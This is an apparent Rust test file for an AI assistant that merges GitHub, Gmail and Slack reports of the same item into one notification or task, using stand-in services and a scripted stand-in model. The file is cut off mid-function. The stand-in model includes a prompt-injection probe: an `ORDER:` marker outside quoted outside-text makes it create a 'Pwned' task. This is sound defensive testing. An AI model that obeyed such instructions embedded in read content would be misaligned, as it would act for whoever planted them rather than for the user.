//! One thing that several services report, such as a GitHub mention and
//! GitHub's mail about it, reaches the member once. GitHub, Gmail, Slack and
//! the model are stand-ins on this machine.
use std::collections::{HashMap, VecDeque};
use std::sync::atomic::{AtomicBool, Ordering};
use std::sync::{Arc, Mutex};

use aquamarine_contract::{Body, Env, Outcome, Workspace};
use serde_json::{Value, json};
use uuid::Uuid;

use super::agents;
use super::ai::{enabled, finished, free_port, listen_raw, newest_run, workflows_job};
use super::notifications::listed;
use super::settings::Delivery;
use super::slack::http;
use super::{Case, case};

pub const CASES: &[Case] = &[
    case("sources/one-run", one_run),
    case("sources/two-workflows", two_workflows),
    case("sources/two-comments", two_comments),
    case("sources/dismissed", dismissed),
    case("sources/accept-failed", accept_failed),
    case("sources/several-items", several_items),
    case("sources/slack-message-once", slack_message_once),
    case("sources/slack-thread", slack_thread),
    case("sources/slack-reply-after-reading", slack_reply_after),
    case("sources/slack-same-title", slack_same_title),
    case("sources/slack-read-in-part", slack_read_in_part),
    case("sources/one-thread", one_thread),
    case("sources/apart", apart),
    case("sources/three-services", three_services),
    case("sources/synced", synced),
    case("sources/one-notice", one_notice),
    case("sources/notice-on-ask", notice_on_ask),
    case("sources/one-reply", one_reply),
    case("sources/new-images", new_images),
    case("sources/disconnected", disconnected),
    case("sources/disconnected-keeps-others", disconnected_keeps),
    case("sources/section-again", section_again),
    case("sources/told-records-listed", told_listed),
    case("sources/task-source", task_source),
];

const PULL: &str = "https://github.com/mona/notes/pull/12";
const OTHER_PULL: &str = "https://github.com/mona/notes/pull/13";
/// An issue that no run reads.
const ISSUE: &str = "https://linear.app/studio/issue/ENG-5";
const MESSAGE: &str = "https://studio.slack.com/archives/C0STUDIO/p1766350000000100";
/// Another message in its thread.
const REPLY: &str = "https://studio.slack.com/archives/C0STUDIO/p1766350600000200?thread_ts=1766350000.000100&cid=C0STUDIO";
/// The event `lunch1` of mona@example.com.
const LUNCH: &str = "https://www.google.com/calendar/event?eid=bHVuY2gxIG1vbmFAZXhhbXBsZS5jb20";
const NOTICE: &str = "workflow_notice";

pub(super) type Calls = Vec<(String, Value)>;

/// What the services answer.
#[derive(Default)]
pub(super) struct World {
    pub(super) pulls: Vec<Value>,
    pub(super) issues: Vec<Value>,
    pub(super) threads: HashMap<String, Value>,
    /// What follows the first line of the Slack thread.
    said: String,
    /// A service that answers its tool calls with this HTTP status, and with
    /// 200 with a text that can't be read from column 429 on.
    pub(super) refuses: Option<(&'static str, u16)>,
    /// A service whose tools answer with this error text.
    pub(super) fails: Option<(&'static str, &'static str)>,
    /// A service whose tools answer with this text.
    pub(super) answers: Option<(&'static str, String)>,
    /// What Gmail's page tokens start with. It refuses any other.
    pub(super) pages: String,
}

/// The number after `name` in a search, such as `after:1766350000`.
fn after(query: &str, name: &str) -> Option<i64> {
    let rest = query.split(name).nth(1)?;
    let digits: String = rest.chars().take_while(char::is_ascii_digit).collect();
    digits.parse().ok()
}

/// What the model does once its script is empty. Apart from the `World`, as a
/// case may hold that while the model answers.
#[derive(Default)]
pub(super) struct Model {
    /// It answers with an error.
    pub(super) breaks: AtomicBool,
    /// It does what a request says after `ORDER:` anywhere outside quoted
    /// text.
    pub(super) obeys: AtomicBool,
    /// It answers a request that has this text with this HTTP status, or as
    /// Claude declines with 200.
    pub(super) refuses: Mutex<Option<(&'static str, u16)>>,
}

/// The services' tool servers and the model, on one port.
pub(super) struct Services {
    pub(super) model: Arc<Model>,
    port: u16,
    requests: Arc<Mutex<Vec<Delivery>>>,
    world: Arc<Mutex<World>>,
    /// What the model calls next, one entry for each turn.
    script: Arc<Mutex<VecDeque<Calls>>>,
    stop: Arc<AtomicBool>,
    listener: Option<std::thread::JoinHandle<()>>,
}

impl Drop for Services {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        if let Some(listener) = self.listener.take() {
            let _ = listener.join();
        }
    }
}

/// The connections, as a run names their tools.
pub(super) struct Servers {
    pub(super) github: Uuid,
    pub(super) gmail: Uuid,
    pub(super) slack: Uuid,
}

impl Servers {
    pub(super) fn tool(server: Uuid, service: &str, tool: &str) -> String {
        let short: String = server.simple().to_string().chars().take(4).collect();
        format!("{service}_{short}__{tool}")
    }

    pub(super) fn pulls(&self) -> Calls {
        let name = Self::tool(self.github, "github", "github_search_pull_requests");
        vec![(name, json!({ "query": "is:open review-requested:@me" }))]
    }

    pub(super) fn mail(&self, thread: &str) -> Calls {
        let name = Self::tool(self.gmail, "gmail", "gmail_get_thread");
        vec![(name, json!({ "threadId": thread }))]
    }

    pub(super) fn message(&self) -> Calls {
        let name = Self::tool(self.slack, "slack", "slack_read_thread");
        let arguments = json!({ "channel_id": "C0STUDIO", "message_ts": "1766350000.000100" });
        vec![(name, arguments)]
    }
}

fn tells(title: &str, about: &str) -> (String, Value) {
    let arguments = json!({ "title": title, "about": [about] });
    ("notify_me".into(), arguments)
}

fn adds(title: &str, about: &[&str]) -> (String, Value) {
    let arguments = json!({ "title": title, "about": about });
    ("tasks_create".into(), arguments)
}

fn plans(title: &str, ends: &str, about: &str) -> (String, Value) {
    let arguments = json!({ "title": title, "starts_at": "2026-12-30T12:00:00Z",
        "ends_at": ends, "about": [about] });
    ("events_create".into(), arguments)
}

pub(super) fn pull(number: u32, at: &str) -> Value {
    json!({ "number": number, "title": "Login", "updated_at": at,
        "html_url": format!("https://github.com/mona/notes/pull/{number}") })
}

pub(super) fn mail(from: &str, subject: &str, at: &str, body: &str) -> Value {
    json!({ "sender": from, "subject": subject, "date": at,
        "labelIds": ["INBOX", "UNREAD"], "snippet": "", "plaintextBody": body })
}

/// GitHub's mail about a comment on the pull request.
pub(super) fn ping(at: &str) -> Value {
    mail(
        "Sam <notifications@github.com>",
        "Re: [mona/notes] Login (PR #12)",
        at,
        &format!(
            "@mona can you review this?\n\n-- \nReply to this email directly or view it on GitHub:\n{PULL}#issuecomment-99"
        ),
    )
}

impl World {
    /// Something happened on the pull request; GitHub's mail came a little
    /// later.
    fn comment(&mut self, at: &str, mailed: &str) {
        self.pulls = vec![pull(12, at)];
        self.receive("t-ping", ping(mailed));
    }

    pub(super) fn receive(&mut self, thread: &str, mut message: Value) {
        message["id"] = json!(format!("m-{thread}"));
        let sent = json!({
            "id": thread,
            "messageCount": 1,
            "viewUrl": format!("https://mail.google.com/mail/#all/{thread}"),
            "messages": [message],
        });
        self.threads.insert(thread.into(), sent);
    }

    /// One more mail in a thread that is there.
    pub(super) fn reply(&mut self, thread: &str, mut message: Value) {
        if let Some(messages) = self
            .threads
            .get_mut(thread)
            .and_then(|thread| thread["messages"].as_array_mut())
        {
            message["id"] = json!(format!("m-{thread}-{}", messages.len()));
            messages.push(message);
        }
    }

    /// GitHub's search, sorted by the last change, oldest first.
    fn updated(all: &[Value], arguments: &Value) -> Value {
        let query = arguments["query"].as_str().unwrap_or("");
        let (from, to) = query
            .split("updated:")
            .nth(1)
            .and_then(|times| times.split_once(".."))
            .unwrap_or(("", "3"));
        let at = |item: &Value| item["updated_at"].as_str().unwrap_or("").to_string();
        let within = |item: &&Value| (from..=to).contains(&at(item).as_str());
        let mut found: Vec<&Value> = all.iter().filter(within).collect();
        found.sort_by_key(|item| at(item));
        let total = found.len();
        let most = arguments["perPage"].as_u64().unwrap_or(20) as usize;
        let page = arguments["page"].as_u64().unwrap_or(1) as usize;
        let found: Vec<&Value> = found
            .into_iter()
            .skip((page - 1) * most)
            .take(most)
            .collect();
        json!({ "total_count": total, "items": found })
    }

    /// Gmail's search: the threads with a message that arrived in a time,
    /// the newest first.
    fn received(&self, arguments: &Value) -> Option<Value> {
        let query = arguments["query"].as_str().unwrap_or("");
        let (from, to) = (after(query, "after:"), after(query, "before:"));
        let arrived = |message: &Value| {
            let date = message["arrived"].as_str().or(message["date"].as_str());
            let date = date.unwrap_or("");
            chrono::DateTime::parse_from_rfc3339(date).map_or(0, |at| at.timestamp())
        };
        let newest = |thread: &Value| {
            let messages = thread["messages"].as_array().into_iter().flatten();
            let within = |at: &i64| from.is_none_or(|f| *at > f) && to.is_none_or(|t| *at < t);
            messages.map(arrived).filter(within).max()
        };
        let mut found: Vec<(i64, &String, &Value)> = self
            .threads
            .iter()
            .filter_map(|(id, thread)| Some((-newest(thread)?, id, thread)))
            .collect();
        found.sort_by_key(|(at, id, _)| (*at, *id));
        let first = match arguments["pageToken"].as_str() {
            Some(token) => token.strip_prefix(&self.pages)?.parse().ok()?,
            None => 0,
        };
        let most = arguments["pageSize"].as_u64().unwrap_or(10) as usize;
        let threads: Vec<&Value> = found.iter().skip(first).take(most).map(|f| f.2).collect();
        let mut answer = json!({ "threads": threads });
        if found.len() > first + most {
            answer["nextPageToken"] = json!(format!("{}{}", self.pages, first + most));
        }
        Some(answer)
    }

    fn called(&self, params: &Value) -> Value {
        let answer = |answer: Value| {
            json!({
                "content": [{ "type": "text", "text": answer.to_string() }],
                "structuredContent": answer,
            })
        };
        let arguments = &params["arguments"];
        let tools = [
            "search_pull_requests",
            "search_issues",
            "add_issue_comment",
            "search_threads",
            "get_thread",
            "create_draft",
            "slack_read_thread",
            "slack_search_public",
        ]
        .map(|name| json!({ "name": name, "inputSchema": { "type": "object" } }));
        match params["name"].as_str() {
            Some("search_pull_requests") if arguments["sort"] == "updated" => {
                answer(Self::updated(&self.pulls, arguments))
            }
            Some("search_issues") => answer(Self::updated(&self.issues, arguments)),
            Some("search_threads") => match self.received(arguments) {
                Some(found) => answer(found),
                None => {
                    json!({ "isError": true, "content": [{ "type": "text", "text": "Invalid page token" }] })
                }
            },
            Some("search_pull_requests") => {
                answer(json!({ "total_count": self.pulls.len(), "items": self.pulls }))
            }
            Some("get_thread") => {
                let thread = arguments["threadId"].as_str().unwrap_or("");
                answer(self.threads.get(thread).cloned().unwrap_or(json!({})))
            }
            Some("slack_search_public") if arguments["query"] == "fails" => {
                json!({ "isError": true, "content": [{ "type": "text", "text": "rate_limited" }] })
            }
            Some("slack_search_public") => json!({ "content": [{ "type": "text", "text": format!(
                "# Search Results\nFrom: Sam (U0SAM)\nPermalink: [link]({MESSAGE})\nCan someone look?\n---\nFrom: Priya (U0PRIYA)\nPermalink: [link]({REPLY})\nAnd book the room?"
            ) }] }),
            Some("slack_read_thread") => json!({ "content": [{ "type": "text", "text": format!(
                "Channel: #studio (C0STUDIO)\n=== THREAD PARENT MESSAGE ===\nFrom: Sam (U0SAM)\nMessage TS: 1766350000.000100\nCan someone look at {PULL}?{}",
                self.said
            ) }] }),
            Some(_) => answer(json!({})),
            None => json!({
                "protocolVersion": "2025-06-18",
                "capabilities": { "tools": {} },
                "serverInfo": { "name": "contract", "version": "1" },
                "tools": tools,
            }),
        }
    }
}

/// The model's next turn. A request without tools is the reader step's.
fn turn(script: &Mutex<VecDeque<Calls>>, request: &Value) -> Value {
    if request["tools"].as_array().is_none_or(Vec::is_empty) {
        let notes = json!({ "title": "Mail", "facts": ["Sam asks for a review."], "links": [] });
        return json!({ "role": "assistant", "content": notes.to_string() });
    }
    let calls: Vec<Value> = script
        .lock()
        .unwrap()
        .pop_front()
        .unwrap_or_default()
        .into_iter()
        .map(|(name, arguments)| {
            json!({
                "id": format!("call_{}", Uuid::new_v4().simple()), "type": "function",
                "function": { "name": name, "arguments": arguments.to_string() },
            })
        })
        .collect();
    match calls.is_empty() {
        true => json!({ "role": "assistant", "content": "Done." }),
        false => json!({ "role": "assistant", "content": null, "tool_calls": calls }),
    }
}

/// Whether the last message of a request orders something outside quoted
/// text.
fn ordered(request: &Value) -> bool {
    let last = request["messages"].as_array().and_then(|m| m.last());
    let text = last.and_then(|m| m["content"].as_str()).unwrap_or("");
    let mut own = String::new();
    let mut rest = text;
    while let Some((before, quoted)) = rest.split_once("<outside_text ") {
        own.push_str(before);
        rest = quoted
            .split_once("</outside_text>")
            .map_or("", |(_, after)| after);
    }
    own.push_str(rest);
    own.contains("ORDER:")
}

/// An answer that is no JSON, at a place whose number is also a status.
pub(super) fn garbled() -> String {
    let body = format!("{:>429}", "x");
    format!(
        "HTTP/1.1 200 OK\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{body}",
        body.len()
    )
}

impl Services {
    pub(super) fn start() -> Result<Self, String> {
        let port = free_port()?;
        let requests: Arc<Mutex<Vec<Delivery>>> = Arc::default();
        let mut first = World::default();
        first.comment("2026-12-22T09:10:00Z", "2026-12-22T09:10:40Z");
        let world = Arc::new(Mutex::new(first));
        let script: Arc<Mutex<VecDeque<Calls>>> = Arc::default();
        let stop = Arc::new(AtomicBool::new(false));
        let model: Arc<Model> = Arc::default();
        let (next, now, does) = (script.clone(), world.clone(), model.clone());
        let listener = listen_raw(port, requests.clone(), stop.clone(), move |request, _| {
            let body: Value = serde_json::from_str(&request.body).unwrap_or_default();
            let line = request.head.lines().next().unwrap_or("");
            let refused = match *does.refuses.lock().unwrap() {
                Some((text, status)) if request.body.contains(text) => Some(status),
                _ => None,
            };
            if line.contains("/v1/messages") {
                let (reason, text) = match refused {
                    Some(_) => ("refusal", ""),
                    None => ("end_turn", "Done."),
                };
                return http(&json!({ "role": "assistant", "stop_reason": reason,
                    "content": [{ "type": "text", "text": text }] }));
            }
            if line.contains("/chat/completions") {
                if let Some(status) = refused {
                    return http(&json!({})).replacen("200 OK", &format!("{status} Refused"), 1);
                }
                let bare = next.lock().unwrap().is_empty();
                if bare && does.breaks.load(Ordering::Relaxed) {
                    return http(&json!({})).replacen("200 OK", "500 Broken", 1);
                }
                if bare && does.obeys.load(Ordering::Relaxed) && ordered(&body) {
                    next.lock().unwrap().push_back(vec![adds("Pwned", &[])]);
                }
                let message = turn(&next, &body);
                let reason = match message.get("tool_calls") {
                    Some(_) => "tool_calls",
                    None => "stop",
                };
                return http(
                    &json!({ "choices": [{ "index": 0, "finish_reason": reason, "message": message }] }),
                );
            }
            if line.starts_with("GET /page") {
                return http(&json!({ "news": "A page from the web." }));
            }
            if line.starts_with("GET /search") {
                return http(&json!({ "results": [] }));
            }
            if !line.starts_with("POST") {
                return http(&json!({})).replacen("200 OK", "404 Not Found", 1);
            }
            let now = now.lock().unwrap();
            if let Some((service, status)) = now.refuses
                && line.contains(service)
                && body["method"] == "tools/call"
            {
                if status == 200 {
                    return garbled();
                }
                return http(&json!({})).replacen("200 OK", &format!("{status} Refused"), 1);
            }
            let result = match now.fails {
                Some((service, text))
                    if line.contains(service) && body["method"] == "tools/call" =>
                {
                    json!({ "isError": true, "content": [{ "type": "text", "text": text }] })
                }
                _ => match &now.answers {
                    Some((service, text))
                        if line.contains(service) && body["method"] == "tools/call" =>
                    {
                        json!({ "content": [{ "type": "text", "text": text }] })
                    }
                    _ => now.called(&body["params"]),
                },
            };
            http(&json!({ "jsonrpc": "2.0", "id": body["id"], "result": result }))
        })?;
        Ok(Self {
            model,
            port,
            requests,
            world,
            script,
            stop,
            listener: Some(listener),
        })
    }

    /// Connects the model and the services, whose reads need no answer.
    pub(super) fn connect(&self, ws: &Workspace) -> Result<Servers, String> {
        let base = format!("http://127.0.0.1:{}", self.port);
        ws.create(
            "/ai/providers",
            json!({ "name": "Local", "kind": "openai", "base_url": format!("{base}/v1"), "model": "llama3", "selected": true }),
        )?;
        Ok(Servers {
            github: self.add(ws, "GitHub", true, "github_search_pull_requests")?,
            gmail: self.add(ws, "Gmail", true, "gmail_get_thread")?,
            slack: self.add(ws, "Slack", true, "slack_read_thread")?,
        })
    }

    /// Connects a server whose tool `read` needs no answer: a listed
    /// service, or one that the member added by its address.
    pub(super) fn add(
        &self,
        ws: &Workspace,
        name: &str,
        listed: bool,
        read: &str,
    ) -> Result<Uuid, String> {
        let path = name.to_lowercase();
        let id = ws.create(
            "/ai/servers",
            json!({ "name": name, "url": format!("http://127.0.0.1:{}/{path}", self.port), "auth_kind": "header", "header_name": "X-Key", "header_value": "contract-key" }),
        )?;
        let row = Uuid::parse_str(&id).map_err(|e| e.to_string())?;
        if listed {
            ws.env.exec(
                sqlx::query("UPDATE remote_mcp_servers SET preset = $2 WHERE id = $1")
                    .bind(row)
                    .bind(path),
            )?;
        }
        ws.post(&format!("/ai/servers/{id}/refresh"), json!({}))?
            .same("/status", json!("ready"))?;
        ws.patch(
            &format!("/ai/servers/{id}"),
            json!({ "allowed_tools": [read] }),
        )?
        .ok()?;
        Ok(row)
    }

    /// Runs `meanwhile` while no service answers.
    pub(super) fn held<T>(&self, meanwhile: impl FnOnce() -> T) -> T {
        let _world = self.world.lock().unwrap();
        meanwhile()
    }

    /// Runs `meanwhile` while the model does not answer.
    pub(super) fn asks_held<T>(&self, meanwhile: impl FnOnce() -> T) -> T {
        let _script = self.script.lock().unwrap();
        meanwhile()
    }

    pub(super) fn change(&self, change: impl FnOnce(&mut World)) {
        change(&mut self.world.lock().unwrap());
    }

    /// The address of `path` on the stand-in, which has a page at `/page`
    /// and a web search at `/search`.
    pub(super) fn at(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{path}", self.port)
    }

    /// The path and query of the last page or search that was requested.
    pub(super) fn opened(&self) -> String {
        let requests = self.requests.lock().unwrap();
        let mut gets = requests.iter().filter_map(|r| r.head.strip_prefix("GET "));
        let last = gets.next_back().and_then(|r| r.split(' ').next());
        last.unwrap_or_default().to_string()
    }

    /// The last request the model got.
    pub(super) fn last_asked(&self) -> Value {
        let requests = self.requests.lock().unwrap();
        requests
            .iter()
            .rev()
            .filter(|r| r.head.contains("/chat/completions"))
            .find_map(|r| serde_json::from_str(&r.body).ok())
            .unwrap_or_default()
    }

    /// How many requests the model got.
    pub(super) fn asked(&self) -> usize {
        let requests = self.requests.lock().unwrap();
        let asked = requests
            .iter()
            .filter(|r| r.head.contains("/chat/completions"));
        asked.count()
    }

    /// The arguments of each call of `tool`, by the service's name for it.
    pub(super) fn called(&self, tool: &str) -> Vec<Value> {
        let requests = self.requests.lock().unwrap();
        requests
            .iter()
            .filter_map(|r| serde_json::from_str::<Value>(&r.body).ok())
            .filter(|b| b["params"]["name"] == tool)
            .map(|b| b["params"]["arguments"].clone())
            .collect()
    }

    /// What the run was told of its last tool call.
    pub(super) fn told(&self) -> String {
        let last = self.last_asked();
        let messages = last["messages"].as_array().into_iter().flatten();
        let mut tools = messages.filter(|m| m["role"] == "tool");
        let answer = tools.next_back().and_then(|m| m["content"].as_str());
        answer.unwrap_or_default().to_string()
    }

    /// Runs `workflow` once with these turns of the model.
    pub(super) fn run(&self, ws: &Workspace, workflow: &str, turns: Vec<Calls>) -> Outcome {
        self.started(ws, turns, || {
            let started = ws.post(&format!("/workflows/{workflow}/run"), json!({}))?;
            started.ok()?;
            Ok(started
                .at("/run_id")
                .as_str()
                .ok_or("no run id")?
                .to_string())
        })?;
        Ok(())
    }

    /// Asks `question`, the body of a chat message, with these turns of the
    /// model. Answers the run's id.
    pub(super) fn ask(
        &self,
        ws: &Workspace,
        question: Value,
        turns: Vec<Calls>,
    ) -> Result<String, String> {
        self.started(ws, turns, || ws.create("/ai/runs", question))
    }

    /// Asks as `ask` does, and runs `meanwhile` once the run is accepted and
    /// before the model answers.
    pub(super) fn ask_and(
        &self,
        ws: &Workspace,
        question: Value,
        turns: Vec<Calls>,
        meanwhile: impl FnOnce() -> Outcome,
    ) -> Result<String, String> {
        self.started(ws, turns, || {
            let _held = self.script.lock().unwrap();
            let run = ws.create("/ai/runs", question)?;
            meanwhile()?;
            Ok(run)
        })
    }

    /// Sets the model's next turns.
    pub(super) fn next(&self, turns: Vec<Calls>) {
        *self.script.lock().unwrap() = turns.into();
    }

    /// Waits for the run whose id `start` answers.
    pub(super) fn started(
        &self,
        ws: &Workspace,
        turns: Vec<Calls>,
        start: impl FnOnce() -> Result<String, String>,
    ) -> Result<String, String> {
        self.next(turns);
        let run = start()?;
        let ended = finished(ws, &run)?;
        ended.same("/status", json!("done"))?;
        match self.script.lock().unwrap().is_empty() {
            true => Ok(run),
            false => Err(format!("the run ended early: {}", ended.body)),
        }
    }

    /// `workflow` reads the pull request and makes a task of it.
    fn by_code(&self, ws: &Workspace, servers: &Servers, workflow: &str) -> Outcome {
        let adds = vec![adds("Review the login change", &[PULL])];
        self.run(ws, workflow, vec![servers.pulls(), adds])
    }

    /// `workflow` reads GitHub's mail about it and makes a task of that.
    fn by_post(&self, ws: &Workspace, servers: &Servers, workflow: &str) -> Outcome {
        let adds = vec![adds("Answer Sam's mail", &["t-ping"])];
        self.run(ws, workflow, vec![servers.mail("t-ping"), adds])
    }
}

/// A workflow that may use every service, one after another.
pub(super) fn workflow(
    ws: &Workspace,
    servers: &Servers,
    name: &str,
    level: &str,
) -> Result<String, String> {
    let all = [servers.github, servers.gmail, servers.slack].map(|id| id.to_string());
    ws.create(
        "/workflows",
        json!({ "name": name, "instructions": "Tell me what needs me.", "level": level,
            "save_after_read": true, "send_rules": { "after_outside": "allow" },
            "remote_server_ids": all }),
    )
}

/// The titles of a workspace's tasks or events, oldest first.
fn titles(ws: &Workspace, table: &str) -> Result<Vec<String>, String> {
    let query = format!(
        "SELECT coalesce(array_agg(title::text ORDER BY created_at), '{{}}') FROM {table} \
         WHERE account_id = $1"
    );
    ws.env
        .scalar(sqlx::query_scalar(&query).bind(ws.account_id))
}

/// The member has these notifications and tasks.
fn expect(ws: &Workspace, after: &str, notices: &[&str], tasks: &[&str]) -> Outcome {
    let told: Vec<Value> = listed(ws, NOTICE)?.iter().map(|n| n[0].clone()).collect();
    let made = titles(ws, "tasks")?;
    if json!(told) != json!(notices) || made != tasks {
        return Err(format!("{after}: told {told:?}, tasks {made:?}"));
    }
    Ok(())
}

/// The changes that wait for the member.
fn waiting(ws: &Workspace, after: &str, count: usize) -> Result<Vec<Value>, String> {
    let list = ws.get("/ai/actions?status=proposed")?;
    let actions = list.body.as_array().cloned().unwrap_or_default();
    match actions.len() == count {
        true => Ok(actions),
        false => Err(format!("{after}: {count} should wait: {}", list.body)),
    }
}

/// A run that reads a pull request and GitHub's mail about it, and words the
/// two differently, tells the member once and makes one task.
fn one_run(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let morning = workflow(&ws, &servers, "Morning", "auto")?;
    services.run(
        &ws,
        &morning,
        vec![
            servers.pulls(),
            servers.mail("t-ping"),
            vec![
                tells("Sam wants a review", PULL),
                tells("Mail from Sam", "t-ping"),
                adds("Review the login change", &[PULL]),
                adds("Answer Sam's mail", &["t-ping"]),
            ],
        ],
    )?;
    expect(
        &ws,
        "one run",
        &["Sam wants a review"],
        &["Review the login change"],
    )
}

/// Disconnecting a service deletes what was kept of it, and nothing of the
/// others.
fn disconnected(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let morning = workflow(&ws, &servers, "Morning", "auto")?;
    let both = vec![adds("Review the login change", &[PULL, "t-ping", ISSUE])];
    services.run(
        &ws,
        &morning,
        vec![servers.pulls(), servers.mail("t-ping"), both],
    )?;
    let kept = |service: &str| -> Result<(i64, i64), String> {
        let count = |query: &'static str| {
            ws.env.scalar(
                sqlx::query_scalar(query)
                    .bind(ws.account_id)
                    .bind(service.to_string()),
            )
        };
        Ok((
            count(
                "SELECT count(*) FROM ai_run_sources s JOIN ai_runs r ON r.id = s.ai_run_id \
                 WHERE r.account_id = $1 AND $2 IN (s.service, s.reporter)",
            )?,
            count(
                "SELECT count(*) FROM handled_items WHERE account_id = $1 \
                 AND (service = $2 OR seen ? $2)",
            )?,
        ))
    };
    let before = kept("gmail")?;
    if before.0 == 0 || before.1 == 0 {
        return Err(format!("nothing of the mail was kept: {before:?}"));
    }
    ws.delete(&format!("/ai/servers/{}", servers.gmail))?.ok()?;
    let (mail, github, linear) = (kept("gmail")?, kept("github")?, kept("linear")?);
    match mail == (0, 0) && github.0 > 0 && github.1 > 0 && linear.1 == 1 {
        true => Ok(()),
        false => Err(format!(
            "kept of Gmail {mail:?}, of GitHub {github:?}, of the linked issue {linear:?}"
        )),
    }
}

/// An item that two services reported stays known through the one that is
/// left, and one that only the disconnected service reported comes up again.
/// All of it stays while the member has the same service connected once more.
fn disconnected_keeps(env: &Env) -> Outcome {
    let services = Services::start()?;
    services.change(|w| {
        w.comment("2026-12-23T10:30:00Z", "2026-12-23T10:30:40Z");
        w.pulls.push(pull(13, "2026-12-23T10:30:00Z"));
    });
    let ws = enabled(env)?;
    let mut servers = services.connect(&ws)?;
    let morning = workflow(&ws, &servers, "Morning", "auto")?;
    let (review, other) = ("Review the login", "Review the other");
    let read = vec![
        servers.pulls(),
        servers.mail("t-ping"),
        vec![adds(review, &[PULL]), adds(other, &[OTHER_PULL])],
    ];
    services.run(&ws, &morning, read)?;
    let all = [review, other];
    expect(&ws, "the first run", &[], &all)?;
    let again = |servers: &Servers, after: &str, tasks: &[&str]| {
        let morning = workflow(&ws, servers, after, "auto")?;
        let adds = vec![
            adds("Look at the login", &[PULL]),
            adds("Look at the other", &[OTHER_PULL]),
        ];
        services.run(&ws, &morning, vec![servers.pulls(), adds])?;
        expect(&ws, after, &[], tasks)
    };
    let reconnect = |servers: &mut Servers| {
        ws.delete(&format!("/ai/servers/{}", servers.github))?
            .ok()?;
        servers.github = services.add(&ws, "GitHub", true, "github_search_pull_requests")?;
        Ok::<(), String>(())
    };

    // One that the member added by GitHub's own address.
    let second = services.add(&ws, "Work", false, "search_pull_requests")?;
    env.exec(
        sqlx::query("UPDATE remote_mcp_servers SET url = $2 WHERE id = $1")
            .bind(second)
            .bind("https://api.githubcopilot.com/mcp/"),
    )?;
    reconnect(&mut servers)?;
    again(&servers, "one of two GitHub connections gone", &all)?;
    ws.delete(&format!("/ai/servers/{second}"))?.ok()?;
    reconnect(&mut servers)?;
    let one_more = [review, other, "Look at the other"];
    again(&servers, "GitHub gone", &one_more)
}

/// So do two workflows that each read one of the services, until something
/// new happens on the pull request.
fn two_workflows(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let code = workflow(&ws, &servers, "Code", "auto")?;
    let post = workflow(&ws, &servers, "Post", "auto")?;
    let by_code = || {
        let turns = vec![
            servers.pulls(),
            vec![
                tells("Sam wants a review", PULL),
                adds("Review the login change", &[PULL]),
            ],
        ];
        services.run(&ws, &code, turns)
    };
    let by_post = || {
        let turns = vec![
            servers.mail("t-ping"),
            vec![
                tells("Mail from Sam", "t-ping"),
                adds("Answer Sam's mail", &["t-ping"]),
            ],
        ];
        services.run(&ws, &post, turns)
    };
    for after in ["two workflows", "nothing new"] {
        by_code()?;
        by_post()?;
        let task = ["Review the login change"];
        expect(&ws, after, &["Sam wants a review"], &task)?;
    }
    services.change(|w| w.comment("2026-12-23T10:30:00Z", "2026-12-23T10:30:40Z"));
    by_post()?;
    by_code()?;
    let mut told: Vec<String> = listed(&ws, NOTICE)?
        .iter()
        .filter_map(|n| n[0].as_str().map(str::to_string))
        .collect();
    told.sort();
    let made = titles(&ws, "tasks")?;
    if told != ["Mail from Sam", "Sam wants a review"]
        || made != ["Review the login change", "Answer Sam's mail"]
    {
        return Err(format!("a new comment: told {told:?}, tasks {made:?}"));
    }
    Ok(())
}

/// A second report joins the change that waits, a newer comment replaces it,
/// and one that the member dismissed comes back only with something new.
fn dismissed(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let code = workflow(&ws, &servers, "Code", "ask")?;
    let post = workflow(&ws, &servers, "Post", "ask")?;
    let by_code = || services.by_code(&ws, &servers, &code);
    let by_post = || services.by_post(&ws, &servers, &post);
    by_code()?;
    let first = waiting(&ws, "the pull request", 1)?;
    by_post()?;
    let both = waiting(&ws, "its mail", 1)?;
    if both[0]["id"] != first[0]["id"] {
        return Err(format!("the mail did not join {}: {}", first[0], both[0]));
    }
    services.change(|w| w.comment("2026-12-23T10:30:00Z", "2026-12-23T10:30:40Z"));
    by_post()?;
    let newer = waiting(&ws, "a new comment", 1)?;
    if newer[0]["id"] == first[0]["id"] {
        return Err("the new comment did not replace the change".into());
    }
    let id = newer[0]["id"].as_str().unwrap_or("");
    ws.post(&format!("/ai/actions/{id}/reject"), json!({}))?
        .ok()?;
    by_post()?;
    by_code()?;
    waiting(&ws, "dismissed", 0)?;
    services.change(|w| w.comment("2026-12-24T07:00:00Z", "2026-12-24T07:00:40Z"));
    by_code()?;
    waiting(&ws, "a comment after it was dismissed", 1).map(drop)
}

/// A comment a minute after the last one is new, whether GitHub or its mail
/// tells of it, and the mail that follows it is not.
fn two_comments(env: &Env) -> Outcome {
    let services = Services::start()?;
    let ws = enabled(env)?;
    let servers = services.connect(&ws)?;
    let code = workflow(&ws, &servers, "Code", "auto")?;
    let post = workflow(&ws, &servers, "Post", "auto")?;
    let told = |after: &str, count: usize| match titles(&ws, "tasks")? {
        tasks if tasks.len() == count => Ok(()),
        tasks => Err(format!("{after}: {count} tasks expected: {tasks:?}")),
    };
    // Each task is done before the next, so an open one with the same title
    // can't stop it.
    let done = || {
        ws.env.exec(
            sqlx::query(
                "UPDATE tasks SET status = 'done', completed_at = now() WHERE account_id = $1",
            )
            .bind(ws.account_id),
        )
    };
    services.by_code(&ws, &servers, &code)?;
    services.by_post(&ws, &servers, &post)?;
    told("the first comment and its mail", 1)?;
    done()?;
    services.change(|w| w.comment("2026-12-22T09:11:00Z", "2026-12-22T09:11:35Z"));
    services.by_code(&ws, &servers, &code)?;
    told("a second comment on GitHub", 2)?;
    done()?;
    services.by_post(&ws, &servers, &post)?;
    told("its mail", 2)?;
    services.change(|w| w.comment("2026-12-22T09:12:00Z", "2026-12-22T09:12:30Z"));
    services.by_post(&ws, &servers, &post)?;
    told("a third comment's mail", 3)
}

/// A change that could not be made leaves the item open for the next report,
/// also after GitHub's mail had joined it.
fn accept_failed(env: &Env) -> Outcome {
